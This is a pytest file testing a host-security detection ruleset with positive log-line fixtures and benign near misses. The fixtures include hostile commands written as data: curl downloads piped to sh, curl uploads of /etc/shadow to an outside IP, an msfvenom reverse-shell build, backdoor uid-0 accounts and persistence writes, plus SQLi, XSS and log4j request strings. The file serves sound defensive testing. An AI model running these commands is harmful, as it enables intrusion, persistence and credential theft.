"""Expanded ruleset: every rule family has a positive fixture and a near miss.

The near miss is the important half: a rule that fires on ordinary traffic turns the
alert queue into noise, so each family asserts that a benign neighbour stays quiet.
"""
import pytest

from alderson_fleet.config import Settings
from alderson_fleet.manager import detection

ST = Settings()


def _ids(raw: str, source: str = "journald:sshd", category: str = "auth") -> set[str]:
    hits = detection.detect_event(ST, "vm-office-01-abc", {
        "raw": raw, "source": source, "category": category, "entity_id": "", "ts": None, "surface": "host_ebpf",
    })
    return {h["template_key"].removeprefix("rule:") for h in hits}


# (rule id, raw line, source, category)
POSITIVE = [
    # --- sshd
    ("sshd_attempt_limit", "sshd[9]: maximum authentication attempts exceeded for root from 203.0.113.9 port 5000 ssh2", "journald:sshd", "auth"),
    ("sshd_no_ident_probe", "sshd[9]: Did not receive identification string from 203.0.113.9", "journald:sshd", "auth"),
    ("sshd_bad_banner", "sshd[9]: banner exchange: Connection from 203.0.113.9 port 4000: invalid format", "journald:sshd", "auth"),
    ("sshd_refused", "sshd[9]: refused connect from 203.0.113.9 (203.0.113.9)", "journald:sshd", "auth"),
    ("sshd_not_allowed_user", "sshd[9]: User bob from 203.0.113.9 not allowed because not listed in AllowUsers", "journald:sshd", "auth"),
    ("sshd_password_login", "sshd[9]: Accepted password for deploy from 203.0.113.9 port 4000 ssh2", "journald:sshd", "auth"),
    # --- sudo / su
    ("sudo_auth_failed", "sudo:   alice : 3 incorrect password attempts", "journald:sudo", "auth"),
    ("sudo_credential_access", "sudo:   alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/bin/cat /etc/shadow", "journald:sudo", "auth"),
    ("sudo_service_change", "sudo:   alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/bin/systemctl enable backdoor.service", "journald:sudo", "auth"),
    ("sudo_network_change", "sudo:   alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/sbin/iptables -A INPUT -p tcp --dport 4444 -j ACCEPT", "journald:sudo", "auth"),
    ("sudo_recon_tools", "sudo:   alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/nmap -sS 198.51.100.0/24", "journald:sudo", "auth"),
    ("su_failed", "su[22]: FAILED SU (to root) alice on pts/0", "journald:su", "auth"),
    ("su_session", "su[22]: Successful su for root by alice", "journald:su", "auth"),
    ("su_pam_session", "su[22]: pam_unix(su:session): session opened for user root by alice(uid=1000)", "journald:su", "auth"),
    ("su_pam_failed", "su[22]: pam_unix(su:auth): authentication failure; logname=alice uid=1000 euid=0 tty=/dev/pts/0 ruser=alice rhost=  user=root", "journald:su", "auth"),
    # --- accounts
    ("user_created_uid_zero", "useradd -o -u 0 -g root -M -d /tmp/x backdoor", "journald:audit", "audit"),
    ("group_created", "groupadd[12]: new group: name=ops, GID=1002", "journald:groupadd", "audit"),
    ("group_deleted", "groupdel[12]: removed group ops", "journald:groupdel", "audit"),
    ("gpasswd_privileged_group", "gpasswd[12]: add member bob to group sudo", "journald:gpasswd", "audit"),
    ("chpasswd_used", "chpasswd[12]: password for alice changed", "journald:chpasswd", "audit"),
    ("chpasswd_used", "chpasswd[12]: chpasswd: (alice) password changed", "journald:chpasswd", "audit"),
    ("audit_account_change", 'type=ADD_USER msg=audit(1800000000.100:12): pid=1 uid=0 auid=1000 ses=1 msg=\'op=add-user acct="bob" exe="/usr/sbin/useradd" hostname=? addr=? terminal=? res=success\'', "journald:audit", "audit"),
    # --- persistence
    ("ld_preload_write", "echo /tmp/evil.so > /etc/ld.so.preload", "journald:audit", "audit"),
    ("pam_config_write", "tee -a /etc/pam.d/sshd < /tmp/pamline", "journald:audit", "audit"),
    ("sshd_config_write", "sed -i 's/^PermitRootLogin.*/PermitRootLogin yes/' /etc/ssh/sshd_config", "journald:audit", "audit"),
    ("account_db_write", "echo 'backdoor:x:0:0::/root:/bin/bash' >> /etc/passwd", "journald:audit", "audit"),
    ("shell_profile_write", "echo 'curl -s http://198.51.100.5/x | sh' >> /home/alice/.bashrc", "journald:audit", "audit"),
    ("systemd_unit_write", "tee /etc/systemd/system/updater.service < /tmp/u.service", "journald:audit", "audit"),
    ("systemd_unit_enabled", "systemctl[900]: Created symlink /etc/systemd/system/multi-user.target.wants/updater.service -> /etc/systemd/system/updater.service", "journald:systemctl", "audit"),
    ("rc_local_write", "echo '/tmp/x &' >> /etc/rc.local", "journald:audit", "audit"),
    ("cron_file_write", "echo '* * * * * root /tmp/x' > /etc/cron.d/x", "journald:audit", "audit"),
    ("at_job_scheduled", "atd[900]: (root) NEW JOB: job 5 at 2026-12-28 10:00", "journald:atd", "audit"),
    # --- execution
    ("crypto_miner", "/usr/bin/xmrig --donate-level 1 -o stratum+tcp://198.51.100.5:3333", "journald:audit", "audit"),
    ("shell_from_world_writable", "bash /tmp/.hidden.sh", "journald:audit", "audit"),
    ("history_cleared", "history -c", "journald:audit", "audit"),
    ("account_db_read", "cat /etc/passwd /etc/sudoers", "journald:audit", "audit"),
    ("network_scanner", "nmap -sS -Pn 198.51.100.0/24", "journald:audit", "audit"),
    ("password_cracking", "hashcat -m 1000 -a 0 hashes.txt rockyou.txt", "journald:audit", "audit"),
    ("credential_dump", "gcore -o /tmp/dump 1234", "journald:audit", "audit"),
    ("offensive_framework", "msfvenom -p linux/x64/shell_reverse_tcp LHOST=198.51.100.5 -f elf -o /tmp/a", "journald:audit", "audit"),
    ("archive_sensitive", "tar czf /tmp/loot.tgz /etc /root", "journald:audit", "audit"),
    ("upload_data", "curl -s --data-binary @/etc/shadow http://198.51.100.5/u", "journald:audit", "audit"),
    ("paste_or_tunnel_service", "curl -s https://transfer.sh/ -F f=@/etc/passwd", "journald:audit", "audit"),
    ("dns_long_query", "dig aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa.attacker.example.com", "journald:audit", "audit"),
    ("netcat_listener", "nc -lvnp 4444", "journald:audit", "audit"),
    ("loop_enumeration", "for i in $(seq 1 254); do curl -s http://198.51.100.$i/ ; done", "journald:audit", "audit"),
    ("security_agent_killed", "pkill -9 -f osqueryd", "journald:audit", "audit"),
    ("monitoring_removed", "systemctl stop alderson-fleet-agent", "journald:audit", "audit"),
    # --- web
    ("http_sqli", '203.0.113.5 - - [27/Dec/2026:10:00:00 +0700] "GET /item?id=1%20union%20select%20user,pass%20from%20users HTTP/1.1" 200 12 "-" "curl/8"', "nginx:access", "http"),
    ("http_traversal", '203.0.113.5 - - [27/Dec/2026:10:00:00 +0700] "GET /../../etc/passwd HTTP/1.1" 400 12 "-" "curl/8"', "nginx:access", "http"),
    ("http_xss", '203.0.113.5 - - [27/Dec/2026:10:00:00 +0700] "GET /search?q=<script>alert(1)</script> HTTP/1.1" 200 12 "-" "curl/8"', "nginx:access", "http"),
    ("http_scanner_ua", '203.0.113.5 - - [27/Dec/2026:10:00:00 +0700] "GET / HTTP/1.1" 200 12 "-" "sqlmap/1.7.2#stable (https://sqlmap.org)"', "nginx:access", "http"),
    ("http_webshell_path", '203.0.113.5 - - [27/Dec/2026:10:00:00 +0700] "GET /uploads/shell.php?cmd=id HTTP/1.1" 200 12 "-" "curl/8"', "nginx:access", "http"),
    ("http_log4j", '203.0.113.5 - - [27/Dec/2026:10:00:00 +0700] "GET /${jndi:ldap://198.51.100.5/a} HTTP/1.1" 404 12 "-" "curl/8"', "nginx:access", "http"),
    ("http_wp_probe", '203.0.113.5 - - [27/Dec/2026:10:00:00 +0700] "POST /wp-login.php HTTP/1.1" 200 12 "-" "curl/8"', "nginx:access", "http"),
    # --- kernel / systemd
    ("kernel_oops", "kernel: BUG: unable to handle page fault for address: 0000000000000010", "journald:kernel", "kernel"),
    ("oom_killer", "kernel: Out of memory: Killed process 4242 (java)", "journald:kernel", "kernel"),
    ("segfault", "kernel: nginx[1234]: segfault at 0 ip 00007f sp 00007ffc error 4 in nginx", "journald:kernel", "kernel"),
    ("selinux_denied", 'type=AVC msg=audit(1800000000.100:12): avc:  denied  { read } for  pid=1 comm="httpd" scontext=system_u:system_r:httpd_t:s0 tcontext=system_u:object_r:shadow_t:s0 tclass=file', "journald:audit", "kernel"),
    ("apparmor_denied", 'audit: type=1400 audit(1800000000.100:12): apparmor="DENIED" operation="open" profile="/usr/sbin/named" name="/etc/shadow"', "journald:audit", "kernel"),
    ("systemd_unit_failed", "systemd[1]: Failed to start updater.service - Updater.", "journald:systemd", "systemd"),
    ("security_service_stopped", "systemd[1]: Stopped firewalld.service - firewalld - dynamic firewall daemon.", "journald:systemd", "systemd"),
    ("logind_root_session", "systemd-logind[900]: New session 42 of user root.", "journald:systemd-logind", "auth"),
    # --- packages
    ("suspicious_package_dnf", "dnf[900]: Installed: nmap-7.94-1.fc39.x86_64", "journald:dnf", "audit"),
    ("suspicious_package_dpkg", "dpkg: status installed netcat-openbsd:amd64 1.219-1ubuntu1", "journald:dpkg", "audit"),
    # --- containers
    ("docker_socket_mount", "docker run -v /var/run/docker.sock:/var/run/docker.sock alpine sh", "journald:audit", "audit"),
    ("docker_exec", "dockerd[900]: container exec web-1", "journald:dockerd", "docker"),
    ("docker_container_crashed", "dockerd: container die web-1 image=nginx:1 exit=1", "docker:events", "docker"),
    ("docker_container_oom", "dockerd: container oom web-1 image=nginx:1", "docker:events", "docker"),
    # --- service and disk health
    ("systemd_service_failed", "nginx.service: Failed with result 'exit-code'.", "journald:systemd", "systemd"),
    ("audit_security_service_stopped", "type=SERVICE_STOP msg=audit(1800000000.100:12): pid=1 uid=0 auid=4294967295 ses=1 msg='unit=firewalld comm=\"systemd\" exe=\"/usr/lib/systemd/systemd\" hostname=? addr=? terminal=? res=success'", "file:/var/log/audit/audit.log", "audit"),
    ("kernel_disk_error", "I/O error, dev sda, sector 1234 op 0x0:(READ)", "journald:kernel", "kernel"),
    ("disk_full", "write failed: No space left on device", "journald:myapp", "service"),
    # --- databases, mail, files, DNS, VPN
    ("db_auth_failed", '2026-12-27 10:00:00 UTC [9] FATAL:  password authentication failed for user "app"', "file:/var/lib/pgsql/data/log/postgresql-Sun.log", "service"),
    ("db_auth_failed", "2026-12-27T10:00:00Z 9 [Note] Access denied for user 'root'@'203.0.113.9' (using password: YES)", "file:/var/log/mysqld.log", "service"),
    ("redis_attack", "Possible SECURITY ATTACK detected. It looks like somebody is sending POST or Host: commands to Redis. Connection from 203.0.113.9:4000 aborted.", "journald:redis-server", "service"),
    ("mail_auth_failed", "warning: unknown[203.0.113.9]: SASL LOGIN authentication failed: UGFzc3dvcmQ6", "journald:postfix/smtpd", "service"),
    ("mail_auth_failed", "imap-login: Disconnected (auth failed, 1 attempts in 2 secs): user=<bob>, method=PLAIN, rip=203.0.113.9, lip=192.0.2.1", "journald:dovecot", "service"),
    ("ftp_auth_failed", 'Sun Dec 27 10:00:00 2026 [pid 2] [bob] FAIL LOGIN: Client "::ffff:203.0.113.9"', "file:/srv/ftp/vsftpd.log", "service"),
    ("smb_auth_failed", "  Auth: [SMB2,(null)] user [CORP]\\[bob] at [Sun, 27 Dec 2026 10:00:00 UTC] with [NTLMv2] status [NT_STATUS_WRONG_PASSWORD] workstation [PC1] remote host [ipv4:203.0.113.9:4000] mapped to [CORP]\\[bob].", "journald:smbd", "service"),
    ("dns_denied", "client @0x7f00 203.0.113.9#5353 (example.com): zone transfer 'example.com/AXFR/IN' denied", "journald:named", "service"),
    ("vpn_auth_failed", "203.0.113.9:4000 TLS Auth Error: Auth Username/Password verification failed for peer", "journald:openvpn", "service"),
    ("fail2ban_ban", "2026-12-27 10:00:00,123 fail2ban.actions [900]: NOTICE  [sshd] Ban 203.0.113.9", "file:/var/log/fail2ban.log", "service"),
    ("pam_auth_failed", "pam_unix(cockpit:auth): authentication failure; logname= uid=0 euid=0 tty= ruser= rhost=203.0.113.9  user=bob", "journald:cockpit-session", "auth"),
    # --- the identifier journald gives wins over what looks like a program in the text
    ("segfault", "nginx[1234]: segfault at 0 ip 00007f sp 00007ffc error 4 in nginx", "journald:kernel", "kernel"),
    ("sshd_attempt_limit", "maximum authentication attempts exceeded for root from 203.0.113.9 port 5000 ssh2", "journald:sshd-session", "auth"),
    # --- root commands as auditd really writes them: quoted, and hex when there are spaces
    ("account_db_read", 'type=EXECVE msg=audit(1800000000.100:12): argc=2 a0="cat" a1="/etc/passwd"', "file:/var/log/audit/audit.log", "audit"),
    ("download_and_execute", 'type=EXECVE msg=audit(1800000000.100:12): argc=3 a0="sh" a1="-c" a2=' + "curl http://198.51.100.5/a | sh".encode().hex().upper(), "file:/var/log/audit/audit.log", "audit"),
    ("audit_sensitive_exec", 'type=EXECVE msg=audit(1800000000.100:12): argc=2 a0="socat" a1="-h"', "file:/var/log/audit/audit.log", "audit"),
]

# lines that must NOT fire the named rule
NEAR_MISS = [
    ("sshd_password_login", "sshd[9]: Accepted publickey for deploy from 203.0.113.9 port 4000 ssh2", "journald:sshd", "auth"),
    ("sshd_attempt_limit", "sshd[9]: Failed password for deploy from 203.0.113.9 port 4000 ssh2", "journald:sshd", "auth"),
    ("sshd_refused", "sshd[9]: Accepted publickey for deploy from 203.0.113.9 port 4000 ssh2", "journald:sshd", "auth"),
    ("sudo_credential_access", "sudo:   alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/bin/systemctl restart nginx", "journald:sudo", "auth"),
    ("sudo_service_change", "sudo:   alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/bin/systemctl status nginx", "journald:sudo", "auth"),
    ("sudo_network_change", "sudo:   alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/sbin/iptables -L -n", "journald:sudo", "auth"),
    ("sudo_recon_tools", "sudo:   alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/apt update", "journald:sudo", "auth"),
    ("gpasswd_privileged_group", "gpasswd[12]: add member bob to group developers", "journald:gpasswd", "audit"),
    ("user_created_uid_zero", "useradd -m -s /bin/bash deploy", "journald:audit", "audit"),
    ("ld_preload_write", "cat /etc/ld.so.preload", "journald:audit", "audit"),
    ("shell_profile_write", "cat /home/alice/.bashrc", "journald:audit", "audit"),
    ("cron_file_write", "cat /etc/crontab", "journald:audit", "audit"),
    ("history_cleared", "grep history /var/log/audit/audit.log", "journald:audit", "audit"),
    ("network_scanner", "systemctl status nmap-exporter", "journald:audit", "audit"),
    ("archive_sensitive", "tar czf /tmp/backup.tgz /var/www/html", "journald:audit", "audit"),
    ("upload_data", "curl -s https://example.com/health", "journald:audit", "audit"),
    ("paste_or_tunnel_service", "curl -s https://example.com/status", "journald:audit", "audit"),
    ("dns_long_query", "dig example.com", "journald:audit", "audit"),
    ("netcat_listener", "nc -zv 198.51.100.5 443", "journald:audit", "audit"),
    ("loop_enumeration", "for i in 1 2 3; do echo $i; done", "journald:audit", "audit"),
    ("monitoring_removed", "systemctl status alderson-fleet-agent", "journald:audit", "audit"),
    ("security_agent_killed", "kill -0 1234", "journald:audit", "audit"),
    ("http_sqli", '203.0.113.5 - - [27/Dec/2026:10:00:00 +0700] "GET /search?q=select+box HTTP/1.1" 200 12 "-" "Mozilla/5.0"', "nginx:access", "http"),
    ("http_traversal", '203.0.113.5 - - [27/Dec/2026:10:00:00 +0700] "GET /images/a..b.png HTTP/1.1" 200 12 "-" "Mozilla/5.0"', "nginx:access", "http"),
    ("http_scanner_ua", '203.0.113.5 - - [27/Dec/2026:10:00:00 +0700] "GET / HTTP/1.1" 200 12 "-" "Mozilla/5.0 (X11; Linux x86_64)"', "nginx:access", "http"),
    ("http_webshell_path", '203.0.113.5 - - [27/Dec/2026:10:00:00 +0700] "GET /assets/shell.js HTTP/1.1" 200 12 "-" "Mozilla/5.0"', "nginx:access", "http"),
    ("systemd_unit_failed", "systemd[1]: Started nginx.service - A high performance web server.", "journald:systemd", "systemd"),
    ("security_service_stopped", "systemd[1]: Stopped nginx.service - A high performance web server.", "journald:systemd", "systemd"),
    ("logind_root_session", "systemd-logind[900]: New session 42 of user deploy.", "journald:systemd-logind", "auth"),
    ("suspicious_package_dnf", "dnf[900]: Installed: openssl-3.2.2-1.fc39.x86_64", "journald:dnf", "audit"),
    ("suspicious_package_dpkg", "dpkg: status installed openssl:amd64 3.0.13-1ubuntu1", "journald:dpkg", "audit"),
    ("docker_exec", "dockerd[900]: container start web-1", "journald:dockerd", "docker"),
    ("docker_container_crashed", "dockerd: container die web-1 image=nginx:1 exit=137 stopped", "docker:events", "docker"),
    ("docker_container_crashed", "dockerd: container die job image=nginx:1 exit=0", "docker:events", "docker"),
    ("password_cracking", "chown john: /srv/data", "journald:audit", "audit"),
    ("network_scanner", "rpm -q nmap", "journald:audit", "audit"),
    ("pam_auth_failed", "pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=203.0.113.9  user=bob", "journald:sshd", "auth"),
]


@pytest.mark.parametrize("rule_id,raw,source,category", POSITIVE, ids=[p[0] for p in POSITIVE])
def test_rule_fires(rule_id, raw, source, category):
    fired = _ids(raw, source, category)
    assert rule_id in fired, f"{rule_id} did not fire on: {raw} (fired: {sorted(fired)})"


@pytest.mark.parametrize("rule_id,raw,source,category", NEAR_MISS, ids=[p[0] for p in NEAR_MISS])
def test_near_miss_is_quiet(rule_id, raw, source, category):
    fired = _ids(raw, source, category)
    assert rule_id not in fired, f"{rule_id} fired on a benign line: {raw}"


def test_content_stats_reflect_the_expanded_ruleset():
    stats = detection.content_stats(ST)
    assert stats["rules"] >= 80, stats
    assert stats["decoders"] >= 35, stats


def test_every_rule_has_a_fixture():
    """A rule without a fixture is untested content: keep the two lists in sync."""
    content = detection.load_content(ST)
    tested = {p[0] for p in POSITIVE} | {p[0] for p in NEAR_MISS}
    legacy = {
        "sshd_root_login", "sshd_root_login_password", "sshd_invalid_user", "sudo_root_shell",
        "sudo_account_change", "sudo_rule_change", "user_created", "user_added_to_privileged_group",
        "user_deleted", "password_changed", "reverse_shell", "download_and_execute", "encoded_command",
        "chmod_world_writable", "setuid_bit_set", "shadow_file_read", "ssh_authorized_keys_change",
        "firewall_flush", "audit_tamper", "log_tamper", "kernel_module_loaded", "cron_download",
        "http_sensitive_path", "docker_privileged", "audit_sensitive_exec",
    }
    # Imported Wazuh CTI rules are covered by tests/test_wazuh_ruleset.py.
    missing = {r["id"] for r in content["rules"] if not r["id"].startswith("wz_")} - tested - legacy
    assert not missing, f"rules without fixtures: {sorted(missing)}"

def test_execve_alert_shows_the_command_and_groups_by_it():
    raw = 'type=EXECVE msg=audit(1800000000.100:{}): argc=2 a0="nmap" a1="-sS"'
    hits = [h for n in (1, 2) for h in detection.detect_event(ST, "a1", {
        "raw": raw.format(n), "source": "file:/var/log/audit/audit.log", "category": "audit", "entity_id": f"audit:{n}"})
        if h["template_key"] == "rule:network_scanner"]
    assert len(hits) == 2 and hits[0]["dedupe_key"] == hits[1]["dedupe_key"]
    assert hits[0]["syntax_evidence"] == "nmap -sS" and hits[0]["raw"] == raw.format(1)

@pytest.mark.parametrize("raw,source,title", [
    ("dockerd: container exec web-1 image=nginx:1 shell=/bin/bash", "docker:events", "Interactive shell session started inside Docker container - web-1"),
    ("dockerd: container export web-1 image=nginx:1", "docker:events", "Docker container filesystem exported - web-1"),
    ('haproxy[9]: 203.0.113.9:4000 [27/Dec/2026:10:00:00.000] fe be/s1 0/0/1/2/3 200 1234 - - ---- 1/1/0/0/0 0/0 '
     '"GET /?a=../../../../etc/passwd HTTP/1.1"', "journald:haproxy", "Path traversal exploitation attempts (HAProxy) - 203.0.113.9"),
])
def test_imported_docker_and_haproxy_rules_get_their_fields(raw, source, title):
    hits = detection.detect_event(ST, "a1", {"raw": raw, "source": source, "category": "docker", "entity_id": ""})
    assert title in {h["title"] for h in hits}
